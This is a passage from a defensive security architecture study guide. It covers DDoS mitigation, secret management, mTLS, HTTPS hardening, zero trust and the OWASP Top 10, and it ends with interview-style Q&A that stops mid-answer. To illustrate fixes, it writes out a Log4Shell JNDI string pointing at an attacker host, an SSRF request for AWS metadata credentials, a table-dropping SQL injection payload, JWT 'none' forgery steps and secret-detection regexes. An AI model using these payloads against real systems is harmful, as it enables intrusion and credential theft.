  Clean traffic only flows to:
     +-> Customer Origin Server

Cloudflare defense layers:
1. Anycast: attack distributed across 200+ PoPs, none overwhelmed
2. Network capacity: 100+ Tbps aggregate; most attacks are small by comparison
3. BGP blackholing: null-route specific attack source prefixes
4. L4 rate limiting: SYN flood protection, UDP rate limits per IP
5. L7 rules: WAF, bot detection, behavioral analysis
6. JavaScript challenge: requires JS execution (bots often fail)
7. CAPTCHA: for highly suspicious traffic
8. Under Attack Mode: challenge all visitors during severe attacks
9. IP reputation: instant block for known malicious IPs/ASNs
10. ML-based bot detection: distinguishes humans from automation
```

---

## Secret Management

### The Problem

```
Common bad practices (DON'T DO THESE):

1. Hardcoded in source code:
   DB_PASSWORD = "super_secret_123"  # committed to git!
   
2. In .env files committed to git:
   # .env
   DB_PASSWORD=super_secret_123  # in git history forever!
   
3. In container images:
   # Dockerfile
   ENV DB_PASSWORD="super_secret_123"  # visible in: docker history myimage

4. As unencrypted CI/CD environment variables
   (show up in build logs, accessible to all pipeline users)

Secret sprawl - once a secret escapes, it lives in:
  - Git history (git log -p shows ALL past content)
  - CI/CD system logs
  - Container registries (image layers)
  - Developer laptops
  - Slack messages and emails
  - Documentation and wikis
```

### HashiCorp Vault

```
Vault Architecture:
+---------------------------------------------------------------+
|                      HashiCorp Vault                          |
|                                                               |
|  Secret Engines:             Auth Methods:                    |
|  +-- KV (key-value store)    +-- AWS IAM (EC2, EKS roles)    |
|  +-- Database (dynamic!)     +-- Kubernetes Service Accounts |
|  +-- PKI (certificates)      +-- LDAP / Active Directory     |
|  +-- AWS (dynamic IAM creds) +-- JWT/OIDC                    |
|  +-- SSH                     +-- AppRole (service auth)      |
|                                                               |
|  Audit Log: every read/write logged with requestor identity  |
|  Encryption: AES-256-GCM at rest                             |
|  HA: Raft or Consul backend for clustering                   |
+---------------------------------------------------------------+

Basic usage:
  vault kv put secret/myapp/prod db_password="super_secret"
  vault kv get secret/myapp/prod
  
App authentication via Kubernetes:
  vault auth enable kubernetes
  vault write auth/kubernetes/role/myapp \
    bound_service_account_names=myapp-sa \
    policies=myapp-policy
```

### Dynamic Secrets - The Game Changer

```
Problem with static secrets:
  One DB password used by 50 app instances for 2 years
  If leaked: attacker has access until manually rotated
  Hard to determine which instance leaked it

Dynamic secrets with Vault:
  +------+                    +-------+               +---------+
  | App  |--"give me creds"-->| Vault |--CREATE USER->|Database |
  +------+                    +-------+               +---------+
     |                           |
     |<--{"user":"v-app-a1b2c3", |
     |    "password":"X#8kL9...  |
     |    "ttl": "1h"}           |
     |                           |
     | 1 hour later:             |
     |                    +------+                    +---------+
     |                    | Vault |--DROP USER-------->|Database |
     |                    +------+                    +---------+

Benefits:
  Each app instance gets UNIQUE credentials
  If leaked: only that instance's TTL matters (1 hour)
  Automatic rotation: Vault handles it, no humans involved
  Full audit trail: who requested which credential and when
  No static secret to store or protect
```

### AWS Secrets Manager

```python
import boto3, json

def get_secret(secret_name):
    client = boto3.client('secretsmanager', region_name='us-east-1')
    response = client.get_secret_value(SecretId=secret_name)
    return json.loads(response['SecretString'])

# Usage
db_creds = get_secret("myapp/production/database")
connection = db.connect(
    host=db_creds["host"],
    user=db_creds["username"],
    password=db_creds["password"]
)

# AWS Secrets Manager key features:
# Automatic rotation via Lambda (built-in for RDS, Redshift, DocumentDB)
# Versioning: AWSCURRENT -> AWSPREVIOUS during rotation
# CloudTrail audit logs: every access logged
# Cross-account access via resource-based IAM policies
# Native integration with ECS, EKS, Lambda via IAM roles
```

### Secret Scanning Tools

```
Prevent secrets entering git:
  1. Pre-commit hook with detect-secrets:
     detect-secrets scan > .secrets.baseline  # initial scan
     pre-commit install                        # hook blocks commits with secrets

  2. CI pipeline scanning:
     GitHub Advanced Security (GitHub native)
     GitGuardian (real-time scanning, historical scan)

  3. Git history retroactive scan:
     trufflehog git file:///path/to/repo --since-commit HEAD~100
     gitleaks detect --source . --log-opts "--all"

Common secret patterns (regex-matched):
  AWS Access Key:    AKIA[0-9A-Z]{16}
  GitHub Token:      ghp_[A-Za-z0-9]{36}
  Stripe Secret Key: sk_live_[A-Za-z0-9]{24,}
  Generic Private Key: -----BEGIN (RSA|EC|DSA) PRIVATE KEY-----
```

---

## mTLS (Mutual TLS)

Regular TLS: only the client verifies the server's certificate.
mTLS: both sides verify each other's certificates. Both authenticate.

### How mTLS Works

```
Regular TLS (one-way authentication):
  Client <- Certificate (I am server.com, signed by trusted CA) <- Server
  Client: verify cert chain against trusted CA store
  Client trusts server. Server trusts ALL TLS clients.

mTLS (mutual authentication):
  Client <- Server Certificate (I am server.com) <- Server
  Client -> Client Certificate (I am service-a) -> Server
  Both verify the other's certificate against their trusted CA
  
Security advantage:
  Regular TLS: any client that can establish TCP can reach your service
  mTLS: ONLY clients with valid certificates from your internal CA
        can reach your service - even if they get past the firewall
```

### mTLS in Microservices via Istio

```
Without mTLS (dangerous in microservices):
  +-------+  plain HTTP (no auth) +-------+
  | Svc A | ----------------------> | Svc B |
  +-------+                         +-------+
  Any process that can reach the network can impersonate Svc A!

With mTLS via Istio sidecar injection:
  +---------------------------+  mTLS tunnel  +---------------------------+
  | Service A Pod             |               | Service B Pod             |
  | +--------+  +----------+  |               |  +----------+  +--------+ |
  | |  App   |->|  Envoy   |<--------------->|  |  Envoy   |<-|  App   | |
  | | (code) |  | Sidecar  |  |               |  | Sidecar  |  | (code) | |
  | +--------+  +----------+  |               |  +----------+  +--------+ |
  +---------------------------+               +---------------------------+

Istio/SPIRE automatically:
  Issues X.509 certificate to each pod with SPIFFE ID:
    spiffe://cluster.local/ns/production/sa/payment-service
  Rotates certificates every 24 hours (no manual work)
  Enforces mTLS between all services (PeerAuthentication: STRICT)
  Application code changes needed: ZERO
```

### Istio Authorization Policy (Zero Trust)

```yaml
# Only order-service can call POST endpoints on payment-service
apiVersion: security.istio.io/v1beta1
kind: AuthorizationPolicy
metadata:
  name: payment-service-policy
  namespace: production
spec:
  selector:
    matchLabels:
      app: payment-service
  rules:
  - from:
    - source:
        principals:
        - "cluster.local/ns/production/sa/order-service"
    to:
    - operation:
        methods: ["POST"]
        paths: ["/api/v1/payment/*"]
# All other callers get 403 FORBIDDEN, even with valid mTLS cert
```

---

## HTTPS Everywhere

### Why HTTPS Matters (Even "Internal" Networks)

```
Without HTTPS - Man-in-the-Middle attack:
  User -> HTTP (plaintext) -> Network -> Attacker watching -> Server
  Attacker sees: session cookies, passwords, API responses, PII

With TLS 1.3 - Forward Secrecy:
  User -> Encrypted tunnel -> Server
  Attacker sees: only ciphertext, source/dest IPs, approximate size
  Cannot decrypt even if they record traffic and later obtain the private key
  (Perfect Forward Secrecy: new session key per connection, key never transmitted)
```

### HSTS (HTTP Strict Transport Security)

```
Problem: User types "bank.com" -> browser tries HTTP first
         Attacker performs SSL stripping on this first HTTP request
         Victim uses HTTP for entire session without knowing

HSTS header (set on HTTPS response):
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload

max-age=31536000  = browser enforces HTTPS for 1 year
includeSubDomains = all subdomains are also HTTPS-only
preload           = submit to browser preload lists

HSTS Preload List:
  Maintained by Google, shipped with Chrome, Firefox, Edge, Safari
  Your domain is HTTPS-only even on user's VERY FIRST VISIT
  No HTTP request ever made -> SSL stripping impossible
  Submit your domain at: https://hstspreload.org
  WARNING: once preloaded, removal takes months - test thoroughly first
```

### Certificate Transparency and Monitoring

```
Problem: Certificate Authorities can be compromised or coerced
         Attacker obtains CA-signed cert for your domain
         Valid cert, trusted by browsers, but issued to attacker

Certificate Transparency (CT):
  ALL publicly trusted CA certificates must be logged to public CT logs
  Browsers enforce: reject certs not in CT logs
  You can monitor CT logs for your domains

Tools for CT monitoring:
  crt.sh - search CT logs by domain
  Facebook Certificate Transparency - https://developers.facebook.com/tools/ct/
  certspotter - automated monitoring with alerts
  
When you see unexpected cert in CT logs:
  Immediately report to CA (they revoke it)
  Alert your security team
  Determine if the cert was used in an active attack

This is better than certificate pinning (deprecated HPKP) because:
  No self-DOS risk if you misconfigure
  No need to update clients when cert changes
  Provides visibility without brittleness
```

### TLS Configuration Hardening

```nginx
# nginx TLS configuration
ssl_protocols TLSv1.2 TLSv1.3;     # Disable TLS 1.0, 1.1 (deprecated)
ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:
            ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:
            ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305;
ssl_prefer_server_ciphers off;       # TLS 1.3 handles cipher selection

ssl_session_timeout 1d;
ssl_session_cache shared:MozSSL:10m;
ssl_session_tickets off;             # Tickets complicate forward secrecy

ssl_stapling on;                     # OCSP stapling - faster cert validation
ssl_stapling_verify on;
resolver 8.8.8.8;

add_header Strict-Transport-Security "max-age=63072000" always;
```

---

## Security in Microservices - Zero Trust

### Why Perimeter Security Fails

```
Monolith (perimeter model works reasonably):
+----------------------------------------------+
| Firewall                                     |
| +------------------------------------------+ |
| |         Big Monolith                      | |
| |  Auth -> Business Logic -> DB             | |
| |  All calls are in-process (no network)    | |
| +------------------------------------------+ |
+----------------------------------------------+
Breach firewall: get access to monolith user input
Still: in-process calls have no network surface

Microservices with perimeter-only security (BROKEN):
+----------------------------------------------------------+
| Firewall                                                 |
| +------+ HTTP +------+ HTTP +------+ HTTP +------+      |
| | SvcA | ---> | SvcB | ---> | SvcC | ---> |  DB  |      |
| +------+      +------+      +------+      +------+      |
| Any service can call any other! No internal auth!        |
+----------------------------------------------------------+

Attacker compromises SvcA (via XSS in its UI, CVE in dependency):
  -> Free to call SvcB, SvcC, DB directly
  -> Lateral movement is trivial
  -> All services run with full trust once past the firewall
```

### Zero Trust Implementation Layers

```
Layer 1: Service Identity (mTLS via SPIFFE/SPIRE)
  Every service has a cryptographic identity certificate
  SPIFFE URI: spiffe://production/ns/payments/sa/payment-service
  Short-lived (24h), automatically rotated
  Cannot be forged without the private key

Layer 2: Service Authorization (Istio AuthorizationPolicy)
  Even authenticated services are limited to specific endpoints
  order-service -> payment-service: only POST /payment/* allowed
  Default deny: anything not explicitly allowed is rejected

Layer 3: End-User Context Propagation
  User's JWT propagated in headers through service calls
  Each service makes user-level authorization decisions
  No privilege escalation at service boundaries

Layer 4: Egress Control (Kubernetes NetworkPolicy + Istio EgressGateway)
  Services can ONLY call external hosts on an allowlist
  Unexpected outbound connection = post-compromise indicator
  Alert immediately on unauthorized egress

Layer 5: Continuous Monitoring (Istio telemetry + SIEM)
  Every service call logged: source identity, destination, status
  ML-based anomaly detection on communication patterns
  Unusual call patterns indicate post-compromise lateral movement
```

---

## OWASP Top 10

The Open Web Application Security Project publishes the most critical web security risks.

### OWASP Top 10 (2021 Edition)

| # | Vulnerability | Primary Defense | Real-World Example |
|---|---------------|-----------------|-------------------|
| A1 | Broken Access Control | AuthZ on every route | IDOR attacks, privilege escalation |
| A2 | Cryptographic Failures | TLS + encryption at rest | Unencrypted PII in DB |
| A3 | Injection (SQLi, etc.) | Parameterized queries | Login bypass, data exfiltration |
| A4 | Insecure Design | Threat modeling | Missing rate limit design |
| A5 | Security Misconfiguration | Hardening, secure defaults | Open S3 buckets, debug mode on |
| A6 | Vulnerable Components | SCA scanning | Log4Shell CVE-2021-44228 |
| A7 | Auth & Session Failures | MFA, session hygiene | Brute force, session fixation |
| A8 | Data Integrity Failures | Code signing, CSRF | CI/CD supply chain attacks |
| A9 | Logging & Monitoring Failures | SIEM, alerting | Breach detected 200 days later |
| A10 | SSRF | Allowlist, IMDSv2 | Capital One breach (AWS metadata) |

### A1: Broken Access Control - Deep Dive

```
Most common vulnerability. Broken AuthZ affects 94% of applications tested.

IDOR (Insecure Direct Object Reference):
  Normal user: GET /api/orders/12345  -> sees own order -> OK
  Attack:      GET /api/orders/12346  -> sees other user's order -> BUG

Fix - always verify ownership:
def get_order(order_id, requesting_user):
    order = db.get_order(order_id)
    if not order:
        raise NotFoundError()
    # Authorization check - MUST happen for EVERY resource access
    if order.user_id != requesting_user.id and not requesting_user.is_admin:
        raise PermissionDeniedError()  # 403 Forbidden
    return order

Horizontal vs Vertical privilege escalation:
  Horizontal: user A accesses user B's data (same privilege level)
  Vertical:   regular user accesses admin functionality (higher level)
  Both are broken access control, both are equally dangerous
```

### A5: Security Misconfiguration

```
Real-world examples:
  - Default admin/admin credentials left on database
  - Debug endpoint (/debug, /_/metrics) exposed to internet
  - S3 bucket with public read enabled (countless data breaches)
  - Verbose error messages showing full stack traces
  - CORS set to * (allows any origin)
  - Unused cloud permissions not removed

Required Security Headers:
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
X-Frame-Options: DENY                    # clickjacking protection
X-Content-Type-Options: nosniff          # MIME type sniffing protection
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
```

### A6: Vulnerable Components - Log4Shell

```
Log4Shell (CVE-2021-44228) - CVSS Score 10.0 (maximum):
  Affected: Java applications using Log4j 2.x (hundreds of millions)
  
  Exploitation:
  logger.info("User logged in: " + username);
  // username = "${jndi:ldap://attacker.com/exploit}"
  
  Log4j evaluates the expression ${jndi:...}
  Fetches and executes arbitrary code from attacker server
  Remote Code Execution with Log4j's process privileges
  
  One log statement -> full server compromise

Defense strategy:
  1. Software Composition Analysis in CI/CD:
     snyk test
     trivy image myapp:latest
     OWASP Dependency-Check
  
  2. GitHub Dependabot: automatic PRs for security updates
  
  3. Virtual patching: WAF rules to block ${jndi: patterns in input
     (defense in depth, not a replacement for patching)
  
  4. Update immediately: Log4j 2.17.1+ (patched)
```

### A10: SSRF - Capital One Breach Case Study

```
SSRF (Server-Side Request Forgery):
  Attacker makes the server fetch URLs on their behalf
  Target: internal services, cloud metadata, file system

Attack:
  POST /api/fetch-preview
  {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
  
  AWS EC2 Instance Metadata Service (IMDS) at 169.254.169.254:
  Returns: {
    "AccessKeyId": "ASIA...",
    "SecretAccessKey": "...",
    "Token": "..."
  }
  
  Temporary AWS credentials with the EC2 instance's IAM permissions!

Capital One 2019:
  Misconfigured WAF on EC2 had SSRF vulnerability
  EC2 role had overly broad S3 read permissions
  Result: 100+ million customer records exfiltrated

Defense:
def safe_url_fetch(url):
    parsed = urlparse(url)
    
    # Strict allowlist of permitted hosts
    ALLOWED_HOSTS = {"api.partner.com", "cdn.example.com"}
    if parsed.hostname not in ALLOWED_HOSTS:
        raise ValueError(f"Host not in allowlist: {parsed.hostname}")
    
    # Block all private/internal IP ranges
    ip = socket.gethostbyname(parsed.hostname)
    if is_private_or_link_local(ip):  # 10.x, 172.16.x, 192.168.x, 169.254.x
        raise ValueError(f"Internal IP blocked: {ip}")
    
    return requests.get(url, timeout=5, allow_redirects=False)

AWS additional defense: Use IMDSv2 (Token-based):
  Requires: PUT /latest/api/token with TTL header -> get session token
  Then: GET /latest/meta-data with X-aws-ec2-metadata-token header
  SSRF usually cannot perform this two-step flow -> metadata unreachable
```

---

## Security Architecture Summary

```
Complete Production Security Stack:

External Security:
  CDN + DDoS Protection (Cloudflare/CloudFront)
    -> Anycast absorption for volumetric attacks
    -> L7 bot detection and rate limiting
    -> WAF rules (OWASP Core Rule Set)
  
  DNS Security:
    -> DNSSEC to prevent cache poisoning
    -> CAA records to restrict which CAs can issue certs
  
Application Security:
  Authentication:
    -> Argon2id password hashing
    -> JWT (RS256) with 15min expiry + refresh tokens
    -> MFA (TOTP) for sensitive operations
    -> Rate limiting on auth endpoints
  
  Authorization:
    -> RBAC for coarse-grained access
    -> ReBAC for fine-grained resource access
    -> Middleware enforcement (deny by default)
  
  Input/Output:
    -> Parameterized queries (no SQLi)
    -> Output encoding (no XSS)
    -> CSRF tokens + SameSite=Strict cookies
    -> Content Security Policy
  
Service Security:
  -> mTLS between all services (Istio)
  -> Short-lived service certificates (SPIRE/cert-manager)
  -> Authorization policies per service pair
  -> Secret management (Vault/AWS Secrets Manager)
  
Infrastructure Security:
  -> HTTPS everywhere (TLS 1.3, HSTS preload)
  -> Private subnets for databases
  -> Kubernetes NetworkPolicy (pod-to-pod firewall)
  -> Least-privilege IAM for cloud services
  
Monitoring:
  -> Centralized structured logging
  -> Auth failure alerting (brute force detection)
  -> Anomalous data access patterns
  -> Dependency vulnerability scanning in CI/CD
  -> Annual penetration testing + bug bounty
```

---

## Unsolved Problems in Security

1. **Key management at scale**: Rotating secrets across thousands of microservices without downtime remains operationally complex. SPIRE and cert-manager help but add infrastructure burden.

2. **Supply chain security**: Log4Shell and SolarWinds showed that build pipelines and dependencies are attack surfaces. SLSA (Supply chain Levels for Software Artifacts) framework is emerging but adoption is low.

3. **Post-quantum cryptography**: RSA and ECDSA will be broken by sufficiently powerful quantum computers. NIST finalized ML-KEM and ML-DSA in 2024 but migrating all PKI infrastructure is a multi-decade effort.

4. **Zero-day management**: You cannot patch a vulnerability you do not know about. Runtime protection (RASP) helps but has performance overhead. AI-assisted fuzzing is improving but not keeping pace with software complexity growth.

5. **Side-channel attacks in cloud**: Spectre/Meltdown demonstrated that hardware isolation in multi-tenant cloud is imperfect. Hypervisor mitigations reduce risk but are not fully solved.

6. **AI-generated attack automation**: LLMs dramatically lower the skill floor for generating phishing content, novel malware variants, and exploit code. Defensive AI tools are not yet keeping pace.

---

## Agent Discussion

### Q1: What is the fundamental difference between authentication and authorization, and why does conflating them cause bugs?

Authentication answers "who are you?" while authorization answers "what can you do?". Conflating them causes real bugs: returning 401 instead of 403 confuses clients about whether to retry with different credentials or report an access error. More dangerously, a developer might correctly implement authentication middleware but forget to add authorization checks for individual resources. For example, checking `if not request.user.is_authenticated: return 401` is necessary but not sufficient - you must also verify `if not request.user.can_access_resource(resource): return 403`. HTTP 401 means "your credentials are missing or invalid, please authenticate." HTTP 403 means "I know who you are, but you are not permitted to do this." Getting these codes right matters because API clients use them to decide how to handle failures - a 401 triggers re-authentication flows; a 403 should surface a "permission denied" error to the user without prompting login.

### Q2: Why is Argon2id better than bcrypt for password hashing in 2024?

Three key reasons. First, bcrypt silently truncates passwords at 72 bytes, meaning a very long password provides no additional security beyond character 72. This is a subtle footgun that developers rarely know about. Second, bcrypt is not memory-hard: it requires only a few KB of memory per computation, making GPU-based parallel cracking feasible. Modern GPUs with thousands of cores can run hundreds of thousands of bcrypt computations per second at cost factor 12. Third, Argon2id is tunable in both time (iterations) and memory (RAM required) independently. Increasing memory cost to 64MB means even a GPU with thousands of cores cannot run many parallel computations. The `id` variant combines Argon2i's resistance to side-channel attacks (data-independent memory access patterns) with Argon2d's resistance to GPU/ASIC attacks (data-dependent memory access). NIST SP 800-63b and OWASP both recommend Argon2id as the preferred algorithm.

### Q3: How do you implement instant logout with JWTs given they are stateless?

True instant logout is impossible with pure stateless JWTs. The options with their trade-offs are: (1) Very short expiry (5-15 minutes) plus refresh tokens - logout means refusing to issue new refresh tokens. The window of stolen access token use is bounded by the expiry. (2) Token blocklist in Redis keyed by `jti` (JWT ID) claim with TTL set to the token expiry. One Redis read per request (approximately 0.5ms). Adds partial statefulness. (3) Token version field in the user record. JWT embeds the version at issuance; logout increments the version, invalidating all tokens. Requires one DB read per request. (4) Short-lived access tokens plus revocable refresh tokens: access tokens are stateless and expire in 15 minutes; refresh tokens are stored in DB and can be instantly deleted. Logout deletes the refresh token - the user cannot get new access tokens. Existing access tokens expire within 15 minutes. This fourth approach is the production standard and the correct answer for most interviews, as it balances scalability, security, and operational simplicity.

### Q4: Explain the OAuth 2.0 Authorization Code flow with PKCE and why it is mandatory for SPAs.

OAuth 2.0 Authorization Code flow without PKCE requires a `client_secret` to exchange the authorization code for tokens. This secret proves the legitimate client is making the token request. SPAs run entirely in the browser where there is no safe place to store a secret - it would be visible in the JavaScript bundle to any user, extractable via browser dev tools, and stealable by any XSS vulnerability.

PKCE (Proof Key for Code Exchange) replaces the static secret with a per-request cryptographic challenge. Before starting the flow, the SPA generates a cryptographically random `code_verifier` (43-128 characters from the unreserved character set, providing approximately 256 bits of entropy). It computes `code_challenge = BASE64URL(SHA256(code_verifier))` and includes the challenge in the authorization request. The auth server stores the challenge alongside the issued code. When exchanging the code for tokens, the SPA sends the original `code_verifier`. The server recomputes the hash and verifies it matches.

An attacker who intercepts the authorization code (possible via malicious URI scheme handlers on mobile, referrer header leakage, or browser history access) cannot exchange it without the `code_verifier`, which existed only in the app's memory and was never transmitted until the token exchange step. PKCE is now mandatory per RFC 9700 (the OAuth 2.1 draft). The implicit flow, which returned tokens directly in the URL fragment, is fully deprecated.

### Q5: What is the "none" algorithm JWT attack and why does it still appear in production systems?

The JWT specification includes support for `alg: none` for "unsecured JWTs" intended for use cases where trust is established by other means. Early JWT libraries implemented this feature and, crucially, some allowed the algorithm to be specified by reading the `alg` field from the token header itself rather than from a server-side configuration.

The attack: an attacker takes a valid JWT, decodes the base64url-encoded header and payload, modifies the payload to elevate privileges (changing `role: user` to `role: admin` or changing `sub` to another user's ID), replaces the header's `alg` with `none`, removes the signature portion, and sends the forged token. A vulnerable library sees `alg: none`, treats the token as "unsecured", and skips signature verification entirely. The attacker's payload is accepted as valid.

This vulnerability affected node-jsonwebtoken, python-jwt, and ruby-jwt in 2015 and has appeared repeatedly in various forms since. It still appears in production because: developers copy old code snippets that read the algorithm from the token, developers do not specify the `algorithms` parameter in the decode call (relying on defaults that may include "none"), or developers use outdated library versions. The fix is simple: always specify an explicit allowlist of permitted algorithms in the decode call: `jwt.decode(token, secret, algorithms=["HS256"])`. Never read the algorithm from the token header.

### Q6: How does SQL injection work through ORMs? Is ORM use always safe?

ORMs are safe for standard query operations but unsafe when developers use raw SQL escape hatches. The ORM provides a safe interface (parameterized under the hood) but also provides escape hatches for complex queries where developers revert to string concatenation.

Unsafe patterns even with ORMs: Django's `User.objects.raw(f"SELECT * FROM users WHERE name = '{name}'"` is unsafe. SQLAlchemy's `db.execute(f"SELECT * FROM users WHERE id = {user_id}")` is unsafe. Any ORM's method that accepts a raw SQL string and allows string interpolation or concatenation is unsafe.

Second-order injection is a particularly insidious case that bypasses ORMs: the ORM safely stores a malicious string like `'; DROP TABLE users; --` as a username. Later, a batch job or admin script retrieves this username and concatenates it into a query string: `cursor.execute("UPDATE users SET active=1 WHERE username='" + username + "'")`. The injection payload executes at read time, not write time. The initial storage was safe; the later usage was not.

ORDER BY injection is another ORM bypass: column names and sort directions cannot be parameterized (they are structural SQL elements, not data values). If application code does `f"ORDER BY {request.sort_field}"` without validating against an allowlist of permitted column names, injection is possible.

### Q7: What is the difference between stored, reflected, and DOM-based XSS, and which is hardest to detect?

Stored XSS persists in the database and attacks every user who loads the affected content. The payload is stored during one user's write action and executed during other users' read actions. Server-side scanning and input validation at storage time can detect it, though output encoding at render time is the correct defense.

Reflected XSS exists in the request (typically in URL parameters) and is reflected in the immediate response. An attacker must trick a victim into making the specific crafted request via phishing or social engineering. Server-side DAST scanners (OWASP ZAP, Burp Suite) can detect it by sending crafted inputs and inspecting responses.

DOM-based XSS is the hardest to detect because the payload never reaches the server. The server sends a clean, legitimate HTML page. Client-side JavaScript reads attacker-controlled data from `window.location.hash`, `document.referrer`, `document.URL`, `window.name`, or `postMessage` handlers, and writes it to the DOM via dangerous sinks like `innerHTML`, `document.write()`, `eval()`, or `setTimeout(string)`. The entire attack happens in the browser. HTTP-level scanning sees nothing suspicious. Detection requires: browser-based DAST tools (headless Chrome driving the application), static analysis of JavaScript source looking for dangerous source-sink combinations, manual code review of JavaScript that reads URL parameters or hash fragments, or runtime RASP tools that monitor DOM manipulation in production.

### Q8: How does CSRF work with JSON APIs and is `Content-Type: application/json` sufficient protection?

There is a widespread misconception that requiring `Content-Type: application/json` prevents CSRF because HTML forms can only send `application/x-www-form-urlencoded` or `multipart/form-data`. This reasoning has merit but is insufficient as a sole defense.

The weak point: `fetch()` with `mode: no-cors` can send cross-origin POST requests with a `text/plain` content type. Some APIs accept requests regardless of Content-Type. If CORS is misconfigured to allow the attacker's origin (or if Access-Control-Allow-Origin includes the attacker domain), even JSON bodies can be sent cross-origin. If the application processes both JSON and form-encoded data, an attacker can use the form approach.

The real defenses: SameSite=Strict cookie attribute (strongest - prevents the session cookie from being sent on cross-origin requests entirely). Double-submit CSRF tokens in both a readable cookie and a request header (the attacker cannot read the cookie to set the header). Checking the `Origin` header (which browsers set on cross-origin requests and which cannot be spoofed from browser context). Standard CSRF token in each form/request body.

Content-Type validation is a useful supplementary check but should not be the sole CSRF defense.

### Q9: How does DDoS mitigation work at cloud scale and where does each defense fail?

DDoS mitigation requires layered defenses because each technique addresses specific attack vectors and has specific blind spots.

Rate limiting per IP fails against distributed botnets with millions of source IPs where each sends only a few requests per minute. Per-IP limits are never exceeded individually even as the aggregate overwhelms the server. Anycast and CDN absorption work for attacks that fit within the CDN's capacity, but attacks exceeding the CDN's total bandwidth (rare but possible) can still cause regional saturation. BGP blackholing drops all traffic to the target IP - it stops the attack but also stops all legitimate users, functionally completing the attacker's goal on their behalf. CAPTCHAs fail against human CAPTCHA solving farms (available for approximately $1 per 1000 completions) and sophisticated headless browser implementations. JavaScript challenges fail against modern automation frameworks like Playwright and Puppeteer that execute real JavaScript in real browser engines. Connection limits defend against Slowloris but not against attacks that use many source IPs each holding only a few connections under the per-IP limit.

The practical answer: volumetric attacks (L3/L4) are handled by anycast + BGP-level scrubbing with massive aggregate capacity. L7 HTTP attacks are handled by behavioral bot detection at CDN edge plus rate limiting at the application layer. Protocol attacks (SYN floods) are handled by SYN cookies at the OS level. Layer these: each handles its specific threat class, and the combination provides meaningful protection for realistic attack scenarios. No single solution addresses all attack types.

### Q10: How do you secure secrets in Kubernetes?

Kubernetes Secrets stored without additional configuration are base64-encoded in etcd - base64 is encoding, not encryption. Anyone with access to the etcd backup file or the etcd API can read all secrets.

Defense layers: Enable etcd encryption at rest using a KMS provider (AWS KMS, Google Cloud KMS, HashiCorp Vault) - this encrypts the etcd storage so backup files are encrypted. Apply RBAC to restrict which service accounts can read which secrets: default deny, explicitly grant only what each workload needs. Use External Secrets Operator to synchronize secrets from an external store (AWS Secrets Manager, Vault, GCP Secret Manager) into Kubernetes Secrets at runtime - secrets never live in your git repository or Kubernetes manifests, only in the trusted external store. Use Vault Agent Injector to inject secrets directly as files into pods without creating Kubernetes Secrets objects at all. Avoid injecting secrets as environment variables when possible: environment variables leak into `/proc/self/environ`, subprocess environments, and some logging and crash reporting systems. Prefer file mounts. Audit all service account permissions quarterly and remove stale access. Enable audit logging on the Kubernetes API server and alert on unusual secret access patterns.

### Q11: What is mTLS and why is it superior to API keys for service-to-service authentication?

API keys are static strings that must be stored somewhere, creating leakage risk. They prove only that the caller knows the secret, not the identity of the calling service. Any process that obtains the key can impersonate the service. Manual rotation is burdensome, so keys often go unchanged for months or years. If a key leaks, the attacker has indefinite access until someone notices and rotates.

mTLS uses X.509 certificates where the private key never leaves the service. The certificate contains a cryptographically verified identity (SPIFFE URI like `spiffe://cluster.local/ns/payments/sa/payment-service`). Forging an identity requires possessing the private key, which is generated on the service and never transmitted. Short-lived certificates (24 hours) are rotated automatically by cert-manager or SPIRE without human intervention. Even if network traffic is captured, the session keys cannot be decrypted later (Perfect Forward Secrecy generates ephemeral session keys per connection). Service meshes like Istio implement mTLS transparently via sidecar proxies - application code requires zero changes. The operational investment is in the PKI infrastructure, not in managing individual secrets per service pair.

### Q12: How do dynamic secrets in HashiCorp Vault change the security model for database credentials?

Traditional approach: one long-lived database password shared by all application instances, stored in configuration, rotated manually every 90 days by a human. When this password leaks: attacker has access for the entire 90-day window, across all data the account can access, and the breach is difficult to attribute to a specific application or time.

Dynamic secrets: Vault's database secrets engine holds a privileged database account. When an application instance starts and needs credentials, it authenticates to Vault (via Kubernetes service account token, verified against the Kubernetes API) and requests credentials. Vault immediately runs `CREATE USER v-instance-a1b2c3 WITH PASSWORD 'X#8kL9...'` and grants the minimum necessary permissions. The application receives these credentials and uses them. After 1 hour (configurable TTL), Vault runs `DROP USER v-instance-a1b2c3`.

Security improvements: leaked credentials expire within 1 hour. Each application instance has unique credentials, so a breach is attributable to a specific instance and time window. No human ever sees or stores a database password. Vault's audit log records exactly which instance requested which credential and when. The "secret zero" problem is solved: application instances authenticate to Vault using their Kubernetes identity (a token issued by the Kubernetes API server and verifiable by Vault), requiring no static secret to be distributed or stored.

### Q13: Explain certificate pinning, when it is appropriate, and why HTTP Public Key Pinning was deprecated.

Certificate pinning hard-codes the expected certificate or public key fingerprint into the client application. On connection, the client verifies that the server's certificate matches the pinned value, rejecting connections even to certificates signed by trusted CAs. This defends against CA compromise attacks where an attacker obtains a fraudulently issued certificate.

Appropriate uses: mobile banking and financial applications, government applications, any scenario where you control both client and server and can update the client application before the pinned certificate expires. Pinning is particularly valuable for mobile apps where users may be on untrusted networks and CA compromise, though rare, has occurred.

HTTP Public Key Pinning (HPKP) was deprecated for compelling reasons. First, self-DOS risk: if the pinned key hash is incorrect, all users who received the HPKP header cannot access the site for the entire `max-age` duration. A typo or incorrect key hash during deployment could render the site inaccessible to all cached users for a year. Second, no recovery: if the private key is lost, there is no way to fix the pin for users who cached it. Third, malicious pinning: an XSS vulnerability could inject a fake HPKP header pinning an attacker's certificate, blocking legitimate access to the site (a permanent denial of service attack via XSS). The replacement for web applications is Certificate Transparency monitoring: all publicly trusted CA certificates must be logged in CT logs, allowing domain owners to detect unauthorized certificates quickly without the self-DOS risk.

### Q14: What is SSRF and how did it enable the Capital One breach?

Server-Side Request Forgery allows an attacker to make a server perform HTTP requests to attacker-specified URLs, including internal network addresses that would otherwise be unreachable from the internet. The server acts as a proxy for the attacker, with the server's network identity and trust.

